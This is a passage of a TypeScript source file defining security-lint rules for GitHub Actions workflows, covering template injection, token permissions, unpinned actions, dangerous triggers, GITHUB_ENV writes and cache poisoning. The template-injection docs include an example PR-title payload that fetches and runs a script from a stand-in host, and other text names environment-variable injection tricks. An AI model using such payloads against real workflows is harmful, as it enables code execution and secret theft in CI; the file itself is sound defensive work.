import { isMap, isScalar, type Range, type YScalar } from "./yaml.ts";
import { addToMap, lineStart } from "./edit.ts";
import {
  findSpans,
  parse,
  type Parsed,
  RUNNER_VARS,
  type Span,
  type Taint,
  taint,
} from "./expressions.ts";
import { entry, type Job, mapAt, type Model, scalarAt, span, type Step, text } from "./model.ts";
import type { Edit, Fix, Severity } from "./types.ts";

export interface Report {
  start: number;
  end: number;
  message: string;
  severity?: Severity;
  help?: string;
  fix?: Fix;
}

export interface Rule {
  /** Same ids as zizmor where the check overlaps, so `# zizmor: ignore[...]` carries over. */
  id: string;
  severity: Severity;
  summary: string;
  /** Why it matters and how to fix it by hand. Printed by `wactions explain <id>`. */
  docs: string;
  check(model: Model, report: (r: Report) => void, strict: boolean): void;
}

const lineOf = (src: string, offset: number) =>
  src.slice(lineStart(src, offset), src.indexOf("\n", offset) >>> 0);

/** Major version of a step's action: from `@v4`, or from the `# v4.2.2` comment on a SHA pin. */
function majorVersion(m: Model, step: Step): number | undefined {
  const uses = text(step.uses) ?? "";
  const ref = uses.slice(uses.indexOf("@") + 1);
  const version = /^[0-9a-f]{40,64}$/i.test(ref)
    ? /#\s*v?(\d+)/.exec(lineOf(m.text, span(step.uses ?? step.node)[0]))
    : /^v?(\d+)/.exec(ref);
  return version ? Number(version[1]) : undefined;
}

/** A step's, job's or workflow's env entry (in that order of precedence), as text. */
function envText(m: Model, job: Job, step: Step, name: string): string | undefined {
  for (const map of [step.env, mapAt(job.node, "env"), mapAt(m.root, "env")]) {
    const value = text(scalarAt(map, name));
    if (value !== undefined) return value;
  }
  return undefined;
}

/** Every `${{ }}` in the file with its parse, computed once per file for the rules that need all. */
const expressionCache = new WeakMap<Model, (Span & { parsed: Parsed | undefined })[]>();
function fileExpressions(m: Model): (Span & { parsed: Parsed | undefined })[] {
  let list = expressionCache.get(m);
  if (list === undefined) {
    list = findSpans(m.text, 0, m.text.length).map((s) =>
      Object.assign(s, { parsed: parse(s.source) }),
    );
    expressionCache.set(m, list);
  }
  return list;
}

const at = (node: { range: Range }) => {
  const [start, end] = span(node);
  return { start, end };
};

// ---------------------------------------------------------------------------

const templateInjection: Rule = {
  id: "template-injection",
  severity: "high",
  summary: "Attacker-controlled `${{ }}` expanded inside a script",
  docs: `GitHub substitutes \${{ }} into a run: script before the shell starts, so a PR title such as
\`"; curl evil.sh | sh; #\` becomes code. Pass the value through env: and read it as a variable,
which the shell never parses as code:

    - run: echo "$TITLE"
      env:
        TITLE: \${{ github.event.pull_request.title }}

Default mode flags data an outsider controls (issue/PR/comment text, branch names, commit
messages; high) and free-text inputs and dispatch payloads (medium). Inputs typed boolean,
number, choice or environment are skipped. --strict also flags step outputs, job outputs and
env (low), which may carry such data.`,
  check(m, report, strict) {
    for (const job of m.jobs) {
      for (const step of job.steps) {
        if (step.run) scan(m, step, step.run, step.shell, report, strict);
        const uses = text(step.uses)?.toLowerCase() ?? "";
        const script = scalarAt(step.with, "script");
        if (uses.startsWith("actions/github-script@") && script) {
          scan(m, step, script, "github-script", report, strict);
        }
      }
    }
  },
};

const RANK: Record<Taint, number> = { safe: 0, maybe: 1, input: 2, attacker: 3 };
const DESCRIBE: Record<Taint, string> = {
  attacker: "is attacker-controlled",
  input: "is free text chosen outside the workflow",
  maybe: "may carry attacker-controlled data",
  safe: "is safe",
};
const NON_TEXT_INPUT = new Set(["boolean", "number", "choice", "environment"]);

/** Taint, with inputs declared as booleans, numbers or choices treated as safe. */
function taintIn(m: Model, path: string): Taint {
  const t = taint(path);
  if (t !== "input") return t;
  const name = /^(?:github\.event\.)?inputs\.([^.]+)$/.exec(path)?.[1];
  const type = name === undefined ? undefined : m.inputTypes.get(name);
  return type !== undefined && NON_TEXT_INPUT.has(type) ? "safe" : t;
}

function scan(
  m: Model,
  step: Step,
  node: YScalar,
  shell: string,
  report: (r: Report) => void,
  strict: boolean,
): void {
  const [from, to] = span(node);
  for (const s of findSpans(m.text, from, to)) {
    const parsed = parse(s.source);
    if (!parsed) continue;
    let worst: Taint = "safe";
    let path = "";
    for (const p of parsed.paths) {
      const t = taintIn(m, p);
      if (RANK[t] > RANK[worst]) [worst, path] = [t, p];
    }
    if (worst === "safe" || (worst === "maybe" && !strict)) continue;
    const where = shell === "github-script" ? "a github-script script" : "a shell script";
    const fix = parsed.pure ? envFix(m, step, node, s, path, shell) : undefined;
    report({
      start: s.start,
      end: s.end,
      severity: worst === "attacker" ? "high" : worst === "input" ? "medium" : "low",
      message: `${path} ${DESCRIBE[worst]} and is expanded straight into ${where}`,
      help:
        shell === "github-script"
          ? "Pass it through the step's env: and read process.env.NAME in the script."
          : "Pass it through the step's env: and reference the variable in the script.",
      ...(fix && { fix }),
    });
  }
}

function envFix(
  m: Model,
  step: Step,
  node: YScalar,
  s: { start: number; end: number; source: string },
  path: string,
  shell: string,
): Fix | undefined {
  const posix = /^(bash|sh)\b/.test(shell);
  const pwsh = /^(pwsh|powershell)\b/.test(shell);
  if (!posix && !pwsh) return undefined;

  const value = `\${{ ${s.source} }}`;
  let name = RUNNER_VARS[path] ?? envName(path);
  let insert: Edit | undefined;
  if (RUNNER_VARS[path] === undefined) {
    const existing = step.env?.items.find(
      (p) =>
        isScalar(p.value) && typeof p.value.value === "string" && p.value.value.trim() === value,
    );
    if (existing && isScalar(existing.key)) {
      name = String(existing.key.value);
    } else {
      for (let i = 2; entry(step.env, name); i++) name = `${envName(path)}_${i}`;
      insert = step.env
        ? addToMap(m.text, step.env, [`${name}: ${value}`])
        : addToMap(m.text, step.node, ["env:", `  ${name}: ${value}`]);
      if (!insert) return undefined;
    }
  }

  // Keep the shell's quoting: inside "…" a bare ${NAME} is equivalent; inside '…' close and
  // reopen around it; unquoted, quote it, which stops word splitting and so may change behaviour.
  let ref: string;
  let safe: boolean;
  if (pwsh) {
    [ref, safe] = [`$env:${name}`, false];
  } else {
    const state = quoteState(m.text, node, s.start);
    ref =
      state === "double" ? `\${${name}}` : state === "single" ? `'"\${${name}}"'` : `"\${${name}}"`;
    safe = state === "double" || state === "single";
  }
  let [start, end] = [s.start, s.end];
  // '…${{ x }}' → '…'"${X}" rather than '…'"${X}"'' : drop quotes that would close on nothing.
  if (ref.startsWith(`'"`) && m.text[end] === "'") [ref, end] = [ref.slice(0, -1), end + 1];
  if (ref.startsWith(`'"`) && m.text[start - 1] === "'") [ref, start] = [ref.slice(1), start - 1];
  const edits: Edit[] = [{ start, end, text: ref }];
  if (insert) edits.push(insert);
  return {
    safe,
    description: `Read it from env ${name} as ${ref}${safe ? "" : " (quoting may change word splitting)"}`,
    edits,
  };
}

/** Shell quote state at `offset` inside a run: script. "unknown" for YAML-quoted scalars. */
function quoteState(
  src: string,
  node: YScalar,
  offset: number,
): "none" | "single" | "double" | "unknown" {
  if (node.type === "QUOTE_DOUBLE" || node.type === "QUOTE_SINGLE") return "unknown";
  let i = span(node)[0];
  if (node.type === "BLOCK_LITERAL" || node.type === "BLOCK_FOLDED") i = src.indexOf("\n", i) + 1;
  let state: "none" | "single" | "double" = "none";
  for (; i < offset; i++) {
    const c = src[i];
    if (state === "single") {
      if (c === "'") state = "none";
    } else if (c === "\\") {
      i++;
    } else if (state === "double") {
      if (c === '"') state = "none";
    } else if (c === "'") {
      state = "single";
    } else if (c === '"') {
      state = "double";
    } else if (c === "#" && /\s/.test(src[i - 1] ?? " ")) {
      // Comment: skip to end of line.
      const nl = src.indexOf("\n", i);
      i = nl === -1 ? offset : nl;
    }
  }
  return state;
}

function envName(path: string): string {
  const parts = path
    .replace(/^github\.event\./, "")
    .split(".")
    .filter((p) => p !== "*");
  const name = parts
    .filter((p) => p !== "outputs")
    .slice(-2)
    .join("_")
    .toUpperCase()
    .replaceAll(/[^A-Z0-9_]/g, "_");
  return /^(GITHUB_|RUNNER_|ACTIONS_|INPUT_)|^(PATH|HOME|IFS|LD_PRELOAD|NODE_OPTIONS|BASH_ENV|ENV)$/.test(
    name,
  )
    ? `EXPR_${name}`
    : name;
}

// ---------------------------------------------------------------------------

const excessivePermissions: Rule = {
  id: "excessive-permissions",
  severity: "medium",
  summary: "GITHUB_TOKEN gets default or write-all permissions",
  docs: `Without a permissions: block, GITHUB_TOKEN gets the repository default, which is
read/write on older repos and orgs. A compromised step can then push code or publish releases.
Declare the least a workflow needs at the top, and widen per job:

    permissions:
      contents: read
    jobs:
      release:
        permissions:
          contents: write

The fix adds \`contents: read\` at the top. It is safe when every step is a known read-only
action and nothing uses the token; otherwise jobs that write need their own block afterwards.`,
  check(m, report) {
    if (m.kind !== "workflow") return;
    const top = entry(m.root, "permissions");
    if (top && isScalar(top.value) && top.value.value === "write-all") {
      report({
        ...at(top.value),
        severity: "high",
        message: "Workflow grants write-all permissions",
      });
    }
    for (const job of m.jobs) {
      const p = entry(job.node, "permissions");
      if (p && isScalar(p.value) && p.value.value === "write-all") {
        report({
          ...at(p.value),
          severity: "high",
          message: `Job ${job.id} grants write-all permissions`,
        });
      }
    }
    // A workflow_call-only workflow runs with whatever token its caller grants.
    if (top || (m.triggers.size === 1 && m.triggers.has("workflow_call"))) return;
    const bare = m.jobs.filter((j) => !entry(j.node, "permissions")).map((j) => j.id);
    const jobs = entry(m.root, "jobs");
    if (bare.length === 0 || !jobs) return;
    const start = lineStart(m.text, span(jobs.key)[0]);
    const nl = m.text.includes("\r\n") ? "\r\n" : "\n";
    const readOnly =
      !/GITHUB_TOKEN|github\.token|GH_TOKEN|\bgh\s|git\s+push|api\.github\.com|secrets\./i.test(
        m.text,
      ) &&
      m.jobs.every(
        (j) =>
          !entry(j.node, "uses") &&
          j.steps.every((st) => READ_ONLY.test(text(st.uses) ?? "actions/checkout@")),
      );
    report({
      ...at(jobs.key),
      severity: "low",
      message: `No permissions: block, so ${bare.length === m.jobs.length ? "every job" : `job ${bare.join(", ")}`} gets the default GITHUB_TOKEN permissions`,
      fix: {
        safe: readOnly,
        description: readOnly
          ? "Add `permissions: contents: read` at the top"
          : "Add `permissions: contents: read` at the top; jobs that write need their own permissions: block",
        edits: [{ start, end: start, text: `permissions:${nl}  contents: read${nl}${nl}` }],
      },
    });
  },
};

// ---------------------------------------------------------------------------

const unpinnedUses: Rule = {
  id: "unpinned-uses",
  severity: "high",
  summary: "Action or image referenced by a mutable tag or branch",
  docs: `Tags and branches can be moved. In tj-actions/changed-files (2025) and trivy-action (2026)
attackers force-pushed tags so every workflow using them ran a credential stealer. Pin to a
full commit SHA and keep the tag as a comment so Dependabot and Renovate still update it:

    uses: actions/checkout@<40-char sha> # v4.2.2

Resolve a tag with: gh api repos/OWNER/REPO/commits/TAG --jq .sha
First-party actions (actions/*, github/*) are medium; third-party ones are high.
Container images (docker://) need an @sha256: digest.`,
  check(m, report) {
    const refs: YScalar[] = [];
    for (const job of m.jobs) {
      const reusable = scalarAt(job.node, "uses");
      if (reusable) refs.push(reusable);
      for (const step of job.steps) if (step.uses) refs.push(step.uses);
    }
    for (const node of refs) {
      const uses = text(node) ?? "";
      // ./path and $/path (same-repo references) are versioned with the workflow itself.
      if (uses.startsWith("./") || uses.startsWith("$/") || uses.includes("${{")) continue;
      if (uses.startsWith("docker://")) {
        if (!uses.includes("@sha256:")) {
          report({
            ...at(node),
            severity: "medium",
            message: `${uses} is not pinned by digest`,
            help: "Pin it as docker://IMAGE@sha256:DIGEST.",
          });
        }
        continue;
      }
      const sep = uses.lastIndexOf("@");
      const ref = sep === -1 ? "" : uses.slice(sep + 1);
      if (/^(?:[0-9a-f]{40}|[0-9a-f]{64})$/i.test(ref)) continue;
      const slug = sep === -1 ? uses : uses.slice(0, sep);
      const [owner = "", repo = ""] = slug.split("/");
      const firstParty = owner.toLowerCase() === "actions" || owner.toLowerCase() === "github";
      report({
        ...at(node),
        severity: firstParty ? "medium" : "high",
        message: ref === "" ? `${uses} has no ref` : `${slug} is pinned to the mutable ref ${ref}`,
        help: `Run \`gh api repos/${owner}/${repo}/commits/${ref || "HEAD"} --jq .sha\` and write \`uses: ${slug}@<sha> # ${ref}\`.`,
      });
    }
  },
};

// ---------------------------------------------------------------------------

const artipacked: Rule = {
  id: "artipacked",
  severity: "medium",
  summary: "actions/checkout leaves the token in .git/config",
  docs: `actions/checkout writes GITHUB_TOKEN into .git/config by default. Any later step, and any
artifact that uploads the workspace, can read it. Set persist-credentials: false and give a
token explicitly to the one step that pushes. Skipped for actions/checkout v6+, which keeps the
credential outside the workspace.

The fix is safe unless a later step in the job talks to a git remote; then it is marked unsafe.`,
  check(m, report) {
    for (const job of m.jobs) {
      job.steps.forEach((step, i) => {
        const uses = text(step.uses)?.toLowerCase() ?? "";
        if (!uses.startsWith("actions/checkout@")) return;
        if (entry(step.with, "persist-credentials")) return;
        // v6+ keeps the credential in $RUNNER_TEMP, not .git/config. SHA pins carry the tag in a comment.
        const major = majorVersion(m, step);
        if (major !== undefined && major >= 6) return;
        const pushes = job.steps
          .slice(i + 1)
          .some(
            (s) =>
              /\bgit\s+(push|pull|fetch|clone|remote|submodule|lfs|ls-remote|commit|tag)\b/.test(
                text(s.run) ?? "",
              ) || /git-auto-commit|create-pull-request|push/i.test(text(s.uses) ?? ""),
          );
        const insert = step.with
          ? addToMap(m.text, step.with, ["persist-credentials: false"])
          : addToMap(m.text, step.node, ["with:", "  persist-credentials: false"]);
        report({
          ...at(step.uses ?? step.node),
          message: "actions/checkout persists GITHUB_TOKEN in .git/config",
          ...(pushes && {
            help: "A later step pushes with git: pass it a token explicitly after fixing.",
          }),
          ...(insert && {
            fix: { safe: !pushes, description: "Set persist-credentials: false", edits: [insert] },
          }),
        });
      });
    }
  },
};

// ---------------------------------------------------------------------------

const READ_ONLY =
  /^(actions\/(checkout|setup-[a-z]+|cache|upload-artifact|download-artifact)|pnpm\/action-setup|oven-sh\/setup-bun|astral-sh\/setup-uv|jdx\/mise-action|dtolnay\/rust-toolchain|swatinem\/rust-cache)@/i;

const DANGEROUS = ["pull_request_target", "workflow_run", "issue_comment"];

const dangerousTriggers: Rule = {
  id: "dangerous-triggers",
  severity: "high",
  summary: "pull_request_target / workflow_run, worst when they check out PR code",
  docs: `pull_request_target, workflow_run and issue_comment run with the base repository's secrets and a
write token, even when a fork or any commenter triggers them. Checking out and building the PR's code there hands both to the
attacker (a "pwn request", as in the 2025 Nx s1ngularity attack). Prefer pull_request. If you
need the privileged trigger, never check out or run PR code in it; pass results between
workflows as artifacts and treat them as untrusted.`,
  check(m, report) {
    const hits = DANGEROUS.filter((t) => m.triggers.has(t));
    if (hits.length === 0) return;
    const on = entry(m.root, "on");
    let pwned = false;
    for (const job of m.jobs) {
      for (const step of job.steps) {
        if (!(text(step.uses)?.toLowerCase() ?? "").startsWith("actions/checkout@")) continue;
        const ref = scalarAt(step.with, "ref");
        const r = text(ref)?.toLowerCase() ?? "";
        if (ref && /pull_request\.head|head_ref|workflow_run\.head|refs\/pull\//.test(r)) {
          pwned = true;
          report({
            ...at(ref),
            severity: "high",
            message: `Checks out untrusted PR code in a ${hits.join("/")} workflow, which has secrets and a write token`,
          });
        }
      }
    }
    if (pwned || !on) return;
    // Point at each trigger's own key when `on:` is a mapping, else at `on:`.
    for (const hit of hits) {
      const key = isMap(on.value) ? (entry(on.value, hit)?.key ?? on.key) : on.key;
      report({
        ...at(key),
        severity: "medium",
        message: `${hit} runs with secrets and a write token on events outsiders can trigger`,
      });
    }
  },
};

// ---------------------------------------------------------------------------

const secretsInherit: Rule = {
  id: "secrets-inherit",
  severity: "medium",
  summary: "Reusable workflow receives every secret",
  docs: `secrets: inherit passes every repository and org secret to the called workflow. Pass only
the ones it needs:

    secrets:
      NPM_TOKEN: \${{ secrets.NPM_TOKEN }}`,
  check(m, report) {
    for (const job of m.jobs) {
      const s = entry(job.node, "secrets");
      if (s && isScalar(s.value) && s.value.value === "inherit") {
        report({
          ...at(scalarAt(job.node, "uses") ?? s.value),
          message: `Job ${job.id} passes every secret to ${text(scalarAt(job.node, "uses")) ?? "a reusable workflow"}`,
        });
      }
    }
  },
};

// ---------------------------------------------------------------------------

const githubEnv: Rule = {
  id: "github-env",
  severity: "high",
  summary: "Untrusted data written to GITHUB_ENV / GITHUB_PATH",
  docs: `A line written to GITHUB_ENV or GITHUB_PATH sets environment variables or PATH for every later
step. If an attacker controls it, a newline lets them add LD_PRELOAD, NODE_OPTIONS or BASH_ENV
and run code in the next step. Values are traced through shell variables, step, job and
workflow env:, and composite-action inputs, so

    env:
      TITLE: \${{ github.event.issue.title }}
    run: echo "TITLE=$TITLE" >> "$GITHUB_ENV"

is reported under any trigger. In pull_request_target and workflow_run workflows any non-literal
write is reported, because those run with secrets. Write to GITHUB_OUTPUT instead, or strip
newlines first.`,
  check(m, report) {
    const privileged = DANGEROUS.some((t) => m.triggers.has(t));
    for (const job of m.jobs) {
      for (const step of job.steps) {
        if (!step.run) continue;
        const [from, to] = span(step.run);
        const script = m.text.slice(from, to);
        const seen = new Set<number>();
        for (const hit of script.matchAll(/GITHUB_(?:ENV|PATH)\b/g)) {
          const at0 = from + hit.index;
          const start = lineStart(m.text, at0);
          const line = lineOf(m.text, at0);
          if (seen.has(start) || !writesDynamic(line)) continue;
          seen.add(start);
          const written = writtenText(script, at0 - from, line);
          const source = traceText(m, job, step, script.slice(0, start - from), written, 0);
          const where = { start: at0, end: at0 + hit[0].length };
          // Inputs count only where an outsider can reach them: a composite action's caller, or a
          // repository_dispatch payload. Dispatch inputs and base branches are set by maintainers.
          const reachable =
            source?.taint === "attacker" ||
            (source?.taint === "input" &&
              (m.kind === "action" || source.path.startsWith("github.event.client_payload")));
          if (source && reachable) {
            const via = source.via === undefined ? "" : ` (via ${source.via})`;
            report({
              ...where,
              severity: source.taint === "attacker" ? "high" : "medium",
              message: `${source.path}${via} ${DESCRIBE[source.taint]} and is written to ${hit[0]}`,
            });
          } else if (privileged && !onlyTrusted(written)) {
            report({
              ...where,
              message: `Writes a non-literal value to ${hit[0]} in a privileged workflow`,
            });
          }
        }
      }
    }
  },
};

/**
 * A line that appends to GITHUB_ENV / GITHUB_PATH with something other than literal text:
 * an expression, a variable, a command substitution or a heredoc body.
 */
function writesDynamic(line: string): boolean {
  if (!/>>?|\btee\b|Out-File|Add-Content|Set-Content/.test(line)) return false;
  // `{ …; } >> "$GITHUB_ENV"` and `done >> "$GITHUB_ENV"` write whatever the block printed.
  if (/^\s*(?:\}|done\b)/.test(line)) return true;
  const rest = line.replaceAll(
    /\$\{?(?:GITHUB_ENV|GITHUB_PATH)\}?|\$env:GITHUB_(?:ENV|PATH)|%GITHUB_(?:ENV|PATH)%/g,
    "",
  );
  return /\$|<<|`/.test(rest);
}

/**
 * The text a write sends: the line itself, plus a heredoc body after it, or the
 * `{ … }` / `do … done` block before it.
 */
function writtenText(script: string, offset: number, line: string): string {
  const lines = script.split("\n");
  let index = script.slice(0, offset).split("\n").length - 1;
  const heredoc = /<<-?\s*['"]?(\w+)['"]?/.exec(line);
  if (heredoc) {
    const body: string[] = [line];
    for (let i = index + 1; i < lines.length; i++) {
      const l = lines[i] ?? "";
      if (l.trim() === heredoc[1]) break;
      body.push(l);
    }
    return body.join("\n");
  }
  if (/^\s*(?:\}|done\b)/.test(line)) {
    const body: string[] = [line];
    let depth = 0;
    for (index--; index >= 0; index--) {
      const l = lines[index] ?? "";
      if (/^\s*(?:\}|done\b)/.test(l)) depth++;
      if (/\{\s*$|\bdo\s*$/.test(l)) {
        if (depth === 0) break;
        depth--;
      }
      body.push(l);
    }
    return body.join("\n");
  }
  return line;
}

/** Writes whose only expansions are runner facts or harmless commands ($HOME, $(date), …). */
function onlyTrusted(written: string): boolean {
  const rest = written
    .replaceAll(
      /\$\{?(?:GITHUB_(?:ENV|PATH|WORKSPACE|SHA|RUN_ID|RUN_NUMBER|REPOSITORY)|RUNNER_\w+|HOME|PWD)\}?/g,
      "",
    )
    .replaceAll(/\$\((?:date|pwd|mktemp|uname|nproc|whoami)\b[^)]*\)/g, "");
  return !/\$|<<|`|^\s*(?:\}|done\b)/m.test(rest);
}

interface Source {
  taint: Taint;
  path: string;
  via?: string;
}

const RUNNER_ENV = /^(?:GITHUB_\w+|RUNNER_\w+|HOME|PATH|PWD|RANDOM|EOF|CI)$/;

/**
 * The most attacker-controlled context that `text` expands, following `${{ }}`,
 * shell variables assigned earlier in the script, and env: entries of the step,
 * job and workflow. Composite-action inputs arrive as `${{ inputs.x }}` in those env
 * entries, so they are covered too.
 */
function traceText(
  m: Model,
  job: Job,
  step: Step,
  before: string,
  input: string,
  depth: number,
): Source | undefined {
  let best: Source | undefined;
  const consider = (s: Source | undefined) => {
    if (s && (!best || RANK[s.taint] > RANK[best.taint])) best = s;
  };
  for (const expr of findSpans(input, 0, input.length)) {
    for (const path of parse(expr.source)?.paths ?? []) {
      const t = taintIn(m, path);
      if (t !== "safe") consider({ taint: t, path });
    }
  }
  if (depth > 4) return best;
  for (const v of input.matchAll(/\$\{?([A-Za-z_]\w*)/g)) {
    const name = v[1] ?? "";
    if (RUNNER_ENV.test(name)) continue;
    // Every assignment before this point (NAME=…, export NAME=…): branches of an if/else may
    // each set it, so take the worst.
    const assigns = [
      ...before.matchAll(
        new RegExp(`^\\s*(?:export\\s+|local\\s+|declare\\s+\\S+\\s+)?${name}=(.*)$`, "gm"),
      ),
    ];
    let found: Source | undefined;
    for (const a of assigns) {
      const s = traceText(m, job, step, before.slice(0, a.index), a[1] ?? "", depth + 1);
      if (s && (!found || RANK[s.taint] > RANK[found.taint])) found = s;
    }
    const fromEnv = envText(m, job, step, name);
    if (assigns.length === 0 && fromEnv !== undefined) {
      found = traceText(m, job, step, "", fromEnv, depth + 1);
    }
    if (found) consider({ ...found, via: found.via ?? name });
  }
  return best;
}

// ---------------------------------------------------------------------------

const overprovisionedSecrets: Rule = {
  id: "overprovisioned-secrets",
  severity: "high",
  summary: "toJSON(secrets) exposes every secret",
  docs: `\${{ toJSON(secrets) }} materialises every secret the workflow can see into one value, which
then leaks through env, logs or a compromised step. Reference the secrets you need by name.`,
  check(m, report) {
    for (const s of fileExpressions(m)) {
      const p = s.parsed;
      if (p && (p.calls.includes("tojson(secrets)") || p.paths.includes("secrets.*"))) {
        report({
          start: s.start,
          end: s.end,
          message: "Reads the whole secrets context instead of a named secret",
        });
      }
    }
  },
};

const insecureCommands: Rule = {
  id: "insecure-commands",
  severity: "high",
  summary: "ACTIONS_ALLOW_UNSECURE_COMMANDS re-enables set-env / add-path",
  docs: `ACTIONS_ALLOW_UNSECURE_COMMANDS=true brings back ::set-env and ::add-path, which GitHub disabled
because any text printed to the log (a PR title, a test name) could set environment variables
and PATH for later steps. Remove it and write to $GITHUB_ENV / $GITHUB_PATH instead.`,
  check(m, report) {
    const maps = [mapAt(m.root, "env")];
    for (const job of m.jobs) {
      maps.push(mapAt(job.node, "env"));
      for (const step of job.steps) maps.push(step.env);
    }
    for (const map of maps) {
      const e = entry(map, "ACTIONS_ALLOW_UNSECURE_COMMANDS");
      if (e && isScalar(e.value) && String(e.value.value).toLowerCase() === "true") {
        report({
          ...at(e.key),
          message: "ACTIONS_ALLOW_UNSECURE_COMMANDS lets log output set env and PATH",
        });
      }
    }
  },
};

// ---------------------------------------------------------------------------

const off = (v: string | undefined) => v === undefined || v === "" || v === "false";

/** Steps that restore a cache, by action, with the inputs that turn it off. */
const CACHE_STEPS: [RegExp, (m: Model, step: Step) => boolean][] = [
  [/^actions\/cache(\/restore)?@/, (_, s) => text(scalarAt(s.with, "lookup-only")) !== "true"],
  [/^actions\/setup-(node|python|java|dotnet)@/, (_, s) => !off(text(scalarAt(s.with, "cache")))],
  // setup-go caches by default from v4.
  [
    /^actions\/setup-go@/,
    (m, s) => text(scalarAt(s.with, "cache")) !== "false" && (majorVersion(m, s) ?? 0) >= 4,
  ],
  [/^ruby\/setup-ruby@/, (_, s) => text(scalarAt(s.with, "bundler-cache")) === "true"],
  [/^astral-sh\/setup-uv@/, (_, s) => text(scalarAt(s.with, "enable-cache")) === "true"],
  [/^swatinem\/rust-cache@/, () => true],
  [/^jdx\/mise-action@/, (_, s) => text(scalarAt(s.with, "cache")) !== "false"],
  [
    /^gradle\/actions\/setup-gradle@/,
    (_, s) => text(scalarAt(s.with, "cache-disabled")) !== "true",
  ],
  [
    /^docker\/build-push-action@/,
    (_, s) => /type=gha/.test(text(scalarAt(s.with, "cache-from")) ?? ""),
  ],
];

/** Commands and actions that publish a release, a package or an image. */
const PUBLISH_RUN =
  /\b(?:(?:npm|pnpm|yarn)(?: npm)? publish|cargo publish|twine upload|uv publish|poetry publish|gem push|gh release (?:create|upload)|docker push|goreleaser)\b/;
const PUBLISH_USES =
  /^(?:pypa\/gh-action-pypi-publish|softprops\/action-gh-release|ncipollo\/release-action|changesets\/action|js-devtools\/npm-publish)@/;

/** The job's permissions (or the workflow's, when the job sets none) grant a write or id-token scope. */
function grantsWrite(m: Model, job: Job): boolean {
  const own = entry(job.node, "permissions")?.value;
  const perms = own ?? entry(m.root, "permissions")?.value;
  if (isScalar(perms)) return perms.value === "write-all";
  if (!isMap(perms)) return false;
  return perms.items.some((p) => isScalar(p.value) && p.value.value === "write");
}

/** Dry runs and checks do not publish. */
const NOT_PUBLISHING =
  /--dry-run|--dry_run|--snapshot|--skip[= ]publish|\bgoreleaser (?:check|build)\b/;

function publishesStep(step: Step): boolean {
  const uses = text(step.uses)?.toLowerCase() ?? "";
  if (uses.startsWith("goreleaser/goreleaser-action@")) {
    const args = text(scalarAt(step.with, "args")) ?? "release";
    return /\brelease\b/.test(args) && !NOT_PUBLISHING.test(args);
  }
  if (PUBLISH_USES.test(uses)) return true;
  return (text(step.run) ?? "")
    .split("\n")
    .some((line) => PUBLISH_RUN.test(line) && !NOT_PUBLISHING.test(line));
}

const cachePoisoning: Rule = {
  id: "cache-poisoning",
  severity: "medium",
  summary: "A job that publishes restores a cache",
  docs: `Caches are shared across workflow runs. If anything that runs on the default branch can be
made to write a poisoned cache entry (a compromised dependency, a pwn request, a malicious
action), a release job that restores that cache builds the attacker's code into what it
publishes. Publishing jobs should start from a clean state: remove \`cache:\` from setup-* actions
and \`actions/cache\` steps there, or use \`lookup-only: true\`.

A job counts as publishing when it runs a publish command (npm/cargo/twine/gem publish, gh
release, docker push) or a publishing action, or when the workflow runs on \`release\` or pushed
tags and the job is granted a write or \`id-token\` permission.`,
  check(m, report) {
    if (m.kind !== "workflow") return;
    const on = entry(m.root, "on")?.value;
    const releaseTrigger =
      m.triggers.has("release") || (isMap(on) && entry(mapAt(on, "push"), "tags") !== undefined);
    for (const job of m.jobs) {
      const publishes =
        (releaseTrigger && grantsWrite(m, job)) || job.steps.some((s) => publishesStep(s));
      if (!publishes) continue;
      for (const step of job.steps) {
        const uses = text(step.uses)?.toLowerCase() ?? "";
        const hit = CACHE_STEPS.find(([re]) => re.test(uses));
        if (!step.uses || !hit?.[1](m, step)) continue;
        report({
          ...at(step.uses),
          message: `${uses.slice(0, uses.indexOf("@"))} restores a cache in job ${job.id}, which publishes`,
          help: "Remove the cache from publishing jobs (drop `cache:` or the actions/cache step), or set `lookup-only: true`.",
        });
      }
    }
  },
};

// ---------------------------------------------------------------------------

const unpinnedImages: Rule = {
  id: "unpinned-images",
  severity: "medium",
  summary: "Job container or service image without a tag or digest",
  docs: `\`container:\` and \`services:\` images run with the job's token and secrets. An image without a
tag, or tagged \`latest\`, runs whatever was pushed last. Pin a tag at least, and a digest for
anything that matters:

    container:
      image: node:22-bookworm@sha256:<digest>

Get the digest with: docker buildx imagetools inspect IMAGE:TAG --format '{{json .Manifest.Digest}}'
--strict also reports tagged images without a digest.`,
  check(m, report, strict) {
    const images: YScalar[] = [];
    for (const job of m.jobs) {
      const container = entry(job.node, "container")?.value;
      if (isScalar(container)) images.push(container);
      const image = scalarAt(mapAt(job.node, "container"), "image");
      if (image) images.push(image);
      for (const svc of mapAt(job.node, "services")?.items ?? []) {
        const img = isMap(svc.value) ? scalarAt(svc.value, "image") : undefined;
        if (img) images.push(img);
      }
    }
    for (const node of images) {
      const image = text(node) ?? "";
      if (image === "" || image.includes("${{") || image.includes("@sha256:")) continue;
      const name = image.slice(image.lastIndexOf("/") + 1);
      const tag = name.includes(":") ? name.slice(name.indexOf(":") + 1) : "";
      const floating = tag === "" || tag === "latest";
      if (!floating && !strict) continue;
      report({
        ...at(node),
        severity: floating ? "medium" : "low",
        message: floating
          ? `Image ${image} floats: ${tag === "" ? "no tag" : "tagged latest"}`
          : `Image ${image} is not pinned by digest`,
        help: `Pin it: docker buildx imagetools inspect ${floating ? `${image.replace(/:latest$/, "")}:<tag>` : image} --format '{{json .Manifest.Digest}}', then write ${image.replace(/:latest$/, "")}${floating ? ":<tag>" : ""}@sha256:<digest>.`,
      });
    }
  },
};

// ---------------------------------------------------------------------------

/** Registries that accept OIDC trusted publishing, and the token variables that bypass it. */
const TOKEN_PUBLISH: { registry: string; run: RegExp; env: string[] }[] = [
  {
    registry: "npm",
    run: /\b(?:npm|pnpm|yarn)(?: npm)? publish\b/,
    env: ["NODE_AUTH_TOKEN", "NPM_TOKEN", "NPM_AUTH_TOKEN"],
  },
  {
    registry: "PyPI",
    run: /\b(?:twine upload|uv publish|poetry publish)\b/,
    env: ["TWINE_PASSWORD", "UV_PUBLISH_TOKEN", "POETRY_PYPI_TOKEN_PYPI"],
  },
  { registry: "crates.io", run: /\bcargo publish\b/, env: ["CARGO_REGISTRY_TOKEN"] },
  { registry: "RubyGems", run: /\bgem push\b/, env: ["GEM_HOST_API_KEY"] },
];

const useTrustedPublishing: Rule = {
  id: "use-trusted-publishing",
  severity: "low",
  summary: "Publishes a package with a long-lived token instead of trusted publishing",
  docs: `npm, PyPI, crates.io and RubyGems accept trusted publishing: the workflow proves who it is with
a short-lived OIDC token, so there is no long-lived secret to steal, and npm adds provenance.
